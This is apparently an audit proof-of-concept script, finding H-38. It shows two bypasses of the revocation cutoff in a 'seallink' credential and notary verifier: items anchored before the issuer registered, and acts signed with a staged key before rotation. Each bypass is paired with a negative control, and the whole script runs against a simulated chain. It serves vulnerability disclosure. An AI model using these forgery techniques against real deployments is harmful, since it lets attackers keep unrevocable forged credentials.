#!/usr/bin/env python3
"""PoC for H-38 [HIGH] — Class I (Confirmed Spec + Impl Exploit):
Unrevocable 0x0b cutoff bypass on revocable credentials & notary acts via
pre-registration (h_anchor < h_firstupdate) & pre-rotation anchoring
(resolve_height = tip + cutoff_height = h_anchor) on unmodified bff37882.
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-H38:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-H38-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(ch: dict[str, Any]) -> dict[str, Any]:
    ki = ch["_fund_k"]
    return sv.make_segwit_input(
        ch["_fund_txid"], 0, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any],
    name: str,
    reg: dict[str, Any],
    owner_pol: dict[str, Any],
    val_obj: dict[str, Any],
    *,
    first_h: int,
    upd_h: int,
    extra_updates: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _make_0x0b_frame(
    issuer_name: str,
    issuer_reg: dict[str, Any],
    role: str,
    comp_pol: dict[str, Any],
    h_c: int,
    prev_name_in: dict[str, Any],
) -> str:
    brk = {
        "compromised_policy": {"m": int(comp_pol["m"]), "pks": sorted(comp_pol["pks"])},
        "genesis": GENESIS,
        "h_c": h_c,
        "issuer": {"name": issuer_name, "registration": issuer_reg},
        "name_input": prev_name_in,
        "role": role,
        "type": "seallink-credential-break/1",
    }
    return sl.encode_opreturn(0x0B, sl.signing_digest(brk).hex(), h_c=h_c).hex()


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # =========================================================================
    # EXPLOIT 1: Pre-registration anchor (h_anchor = 748999 < reg_h = 749000)
    # Mathematically unrevocable via 0x0b (h_c < reg_h -> CHAIN_FRAME_INVALID!)
    # =========================================================================
    ch1 = _make_chain(tip_h=750000)
    k_iss_o, k_iss_c, k_iss_n = _kp("iss-o"), _kp("iss-cred"), _kp("iss-notary")
    k_atk_seal = _kp("attacker-seal")
    k_sub_o = _kp("subj-o")
    iss_reg = {"txid": _h32("iss-fu-tx"), "vout": 0}
    sub_reg = {"txid": _h32("sub-fu-tx"), "vout": 0}

    # Build issuer history first so we know prev_input for the 0x0b updates
    rec_base = _add_name(
        ch1,
        "id/issuer",
        iss_reg,
        k_iss_o["owner_pol"],
        {"link": {"cred": k_iss_c["xonly"], "notary": k_iss_n["xonly"]}},
        first_h=749000,
        upd_h=749010,
    )
    prev_for_brk1 = {"txid": rec_base["updates"][-1]["txid"], "vout": rec_base["updates"][-1]["vout"]}
    brk_tx1 = _h32("brk-cred-749000")
    brk_tx2 = _h32("brk-notary-749000")
    # Earliest legal 0x0b has h_c == reg_h == 749000!
    f_brk_cred = _make_0x0b_frame("id/issuer", iss_reg, "cred", {"m": 1, "pks": [k_iss_c["xonly"]]}, 749000, prev_for_brk1)
    f_brk_notary = _make_0x0b_frame("id/issuer", iss_reg, "notary", {"m": 1, "pks": [k_iss_n["xonly"]]}, 749000, {"txid": brk_tx1, "vout": 0})
    _add_name(
        ch1,
        "id/issuer",
        iss_reg,
        k_iss_o["owner_pol"],
        {"link": {"cred": k_iss_c["xonly"], "notary": k_iss_n["xonly"]}},
        first_h=749000,
        upd_h=749010,
        extra_updates=[
            {"txid": brk_tx1, "confirmed_height": 749050, "value": {"link": {"cred": k_iss_c["xonly"], "notary": k_iss_n["xonly"]}}, "opreturn_hex": f_brk_cred},
            {"txid": brk_tx2, "confirmed_height": 749060, "value": {"link": {"cred": k_iss_c["xonly"], "notary": k_iss_n["xonly"]}}, "opreturn_hex": f_brk_notary},
        ],
    )
    _add_name(ch1, "id/subj", sub_reg, k_sub_o["owner_pol"], {}, first_h=748000, upd_h=748100)

    # Attacker creates attacker-controlled revocation_seal & notary_seal
    atk_cseal_tx, atk_nseal_tx = _h32("atk-cseal"), _h32("atk-nseal")
    _add_tx(ch1, atk_cseal_tx, 748990, {"0": {"script_pubkey_hex": k_atk_seal["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch1, atk_nseal_tx, 748990, {"0": {"script_pubkey_hex": k_atk_seal["p2wpkh_spk"], "value_sat": 1000}})

    iss_pin_c = {"name": "id/issuer", "owner_policy": k_iss_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [k_iss_c["xonly"]]}}
    iss_pin_n = {"name": "id/issuer", "owner_policy": k_iss_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [k_iss_n["xonly"]]}}

    forged_cred = sl.sign_envelope(
        {
            "claims": {"role": "admin"},
            "credential_kind": "subject-claim",
            "genesis": GENESIS,
            "issued_at": ch1["now"] - 60,
            "issuer": iss_pin_c,
            "lifecycle": "revocable",
            "network": "main",
            "not_before_height": 748990,
            "revocation_seal": {"script_policy": k_atk_seal["owner_pol"], "txid": atk_cseal_tx, "vout": 0},
            "subject": {"mode": "name", "name_pin": {"name": "id/subj", "owner_policy": k_sub_o["owner_pol"], "registration": sub_reg}},
            "type": "seallink-credential/1",
        },
        [k_iss_c["sk"]],
    )
    forged_notary = sl.sign_envelope(
        {
            "act_kind": "fact-attestation",
            "attested_at": ch1["now"] - 60,
            "details": {"fact_schema": "seallink/fact-v1", "fact_sha256": _h32("fact-1"), "kind": "fact-attestation"},
            "genesis": GENESIS,
            "lifecycle": "revocable",
            "network": "main",
            "notary": iss_pin_n,
            "notary_seal": {"script_policy": k_atk_seal["owner_pol"], "txid": atk_nseal_tx, "vout": 0},
            "target_sha256": _h32("fact-target"),
            "tip_hash": _bh(748999),
            "tip_height": 748999,
            "type": "seallink-notary/1",
        },
        [k_iss_n["sk"]],
    )
    # Anchor at h_anchor = 748999 < reg_h = 749000!
    cred_pre_atx, notary_pre_atx = _h32("cred-0x09-748999"), _h32("notary-0x04-748999")
    _add_tx(ch1, cred_pre_atx, 748999, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(forged_cred)).hex())
    _add_tx(ch1, notary_pre_atx, 748999, {}, opreturn_hex=sl.encode_opreturn(0x04, sl.content_addr(forged_notary)).hex())

    # POSITIVE EXPLOIT 1: BOTH ADMIT despite earliest legal 0x0b(h_c = reg_h = 749000)!
    r_cred_exp = v.verify_credential(forged_cred, cred_pre_atx, _clean_ch(ch1))
    r_not_exp = v.verify_notary_act(forged_notary, notary_pre_atx, _clean_ch(ch1))
    assert r_cred_exp.verdict == "ADMIT", f"Expected pre-reg cred bypass ADMIT, got {r_cred_exp}"
    assert r_not_exp.verdict == "ADMIT", f"Expected pre-reg notary bypass ADMIT, got {r_not_exp}"

    # Verify mathematically that emitting 0x0b with h_c = 748999 < reg_h = 749000 fails CHAIN_FRAME_INVALID!
    ch1_bad_hc = copy.deepcopy(ch1)
    f_brk_illegal = _make_0x0b_frame("id/issuer", iss_reg, "cred", {"m": 1, "pks": [k_iss_c["xonly"]]}, 748999, prev_for_brk1)
    ch1_bad_hc["names"]["id/issuer"]["updates"][2]["opreturn_hex"] = f_brk_illegal
    _, err_hc_lt_reg = v.resolve_name("id/issuer", _clean_ch(ch1_bad_hc), expected_registration=iss_reg)
    assert err_hc_lt_reg == "CHAIN_FRAME_INVALID", f"Expected h_c < reg_h -> CHAIN_FRAME_INVALID, got {err_hc_lt_reg}"
    print("[PASS] H-38 Exploit 1 (EXPLOIT): Pre-reg revocable cred & notary act anchored at h=748999 < reg_h=749000 ADMIT despite 0x0b(h_c=749000), and h_c=748999 is illegal (CHAIN_FRAME_INVALID)!")

    # NEGATIVE CONTROL 1: Exact same objects anchored at h_anchor == h_c == 749000 REFUSE CRED_ISSUER_CLOSED!
    cred_eq_atx, notary_eq_atx = _h32("cred-0x09-749000"), _h32("notary-0x04-749000")
    _add_tx(ch1, cred_eq_atx, 749000, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(forged_cred)).hex())
    _add_tx(ch1, notary_eq_atx, 749000, {}, opreturn_hex=sl.encode_opreturn(0x04, sl.content_addr(forged_notary)).hex())
    nc_cred = v.verify_credential(forged_cred, cred_eq_atx, _clean_ch(ch1))
    nc_not = v.verify_notary_act(forged_notary, notary_eq_atx, _clean_ch(ch1))
    assert (nc_cred.verdict, nc_cred.refusal_code) == ("REFUSE", "CRED_ISSUER_CLOSED"), nc_cred
    assert (nc_not.verdict, nc_not.refusal_code) == ("REFUSE", "CRED_ISSUER_CLOSED"), nc_not
    print("[PASS] H-38 Neg Control 1: Same revocable cred & notary act anchored at h_anchor == h_c == 749000 REFUSE CRED_ISSUER_CLOSED!")

    # =========================================================================
    # EXPLOIT 2: Pre-rotation TOCTOU 0x0b bypass
    # K1 active at h=748500; leaked staged K2 signs & anchors at h_anchor=748800;
    # issuer rotates to K2 at h=749000 & emits 0x0b(K2, h_c=749000) at h=749050 -> ADMITS!
    # =========================================================================
    ch2 = _make_chain(tip_h=750000)
    k2_o, k2_k1, k2_k2 = _kp("n2-o"), _kp("n2-k1"), _kp("n2-k2")
    n2_reg = {"txid": _h32("n2-fu"), "vout": 0}
    rot_tx = _h32("n2-rot-k2")
    brk_k2_tx = _h32("n2-brk-k2")
    f_brk_k2 = _make_0x0b_frame("id/notary2", n2_reg, "notary", {"m": 1, "pks": [k2_k2["xonly"]]}, 749000, {"txid": rot_tx, "vout": 0})
    _add_name(
        ch2,
        "id/notary2",
        n2_reg,
        k2_o["owner_pol"],
        {"link": {"notary": k2_k1["xonly"]}},
        first_h=748000,
        upd_h=748500,
        extra_updates=[
            {"txid": rot_tx, "confirmed_height": 749000, "value": {"link": {"notary": k2_k2["xonly"]}}},
            {"txid": brk_k2_tx, "confirmed_height": 749050, "value": {"link": {"notary": k2_k2["xonly"]}}, "opreturn_hex": f_brk_k2},
        ],
    )
    _add_tx(ch2, atk_nseal_tx, 748700, {"0": {"script_pubkey_hex": k_atk_seal["p2wpkh_spk"], "value_sat": 1000}})
    n2_pin = {"name": "id/notary2", "owner_policy": k2_o["owner_pol"], "registration": n2_reg, "role_policy": {"m": 1, "pks": [k2_k2["xonly"]]}}
    pre_rot_act = sl.sign_envelope(
        {
            "act_kind": "fact-attestation",
            "attested_at": ch2["now"] - 60,
            "details": {"fact_schema": "seallink/fact-v1", "fact_sha256": _h32("fact-2"), "kind": "fact-attestation"},
            "genesis": GENESIS,
            "lifecycle": "revocable",
            "network": "main",
            "notary": n2_pin,
            "notary_seal": {"script_policy": k_atk_seal["owner_pol"], "txid": atk_nseal_tx, "vout": 0},
            "target_sha256": _h32("fact-target-2"),
            "tip_hash": _bh(748800),
            "tip_height": 748800,
            "type": "seallink-notary/1",
        },
        [k2_k2["sk"]],
    )
    pre_rot_atx = _h32("pre-rot-0x04-748800")
    _add_tx(ch2, pre_rot_atx, 748800, {}, opreturn_hex=sl.encode_opreturn(0x04, sl.content_addr(pre_rot_act)).hex())
    # POSITIVE EXPLOIT 2: K2 wasn't even active at h=748800, and 0x0b(K2, h_c=749000) covers its entire active life, yet ADMITS!
    r2_exp = v.verify_notary_act(pre_rot_act, pre_rot_atx, _clean_ch(ch2))
    assert r2_exp.verdict == "ADMIT", f"Expected pre-rotation TOCTOU bypass ADMIT, got {r2_exp}"

    # NEGATIVE CONTROL 2: Same act if anchored at h_anchor == 749000 == h_c -> REFUSE CRED_ISSUER_CLOSED!
    post_rot_atx = _h32("post-rot-0x04-749000")
    _add_tx(ch2, post_rot_atx, 749000, {}, opreturn_hex=sl.encode_opreturn(0x04, sl.content_addr(pre_rot_act)).hex())
    nc2 = v.verify_notary_act(pre_rot_act, post_rot_atx, _clean_ch(ch2))
    assert (nc2.verdict, nc2.refusal_code) == ("REFUSE", "CRED_ISSUER_CLOSED"), nc2
    print("[PASS] H-38 Exploit 2 + Neg Control 2: Pre-rotation K2 act at h=748800 ADMITS despite 0x0b(K2, h_c=749000); h=749000 REFUSES CRED_ISSUER_CLOSED!")
    print("ALL H-38 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
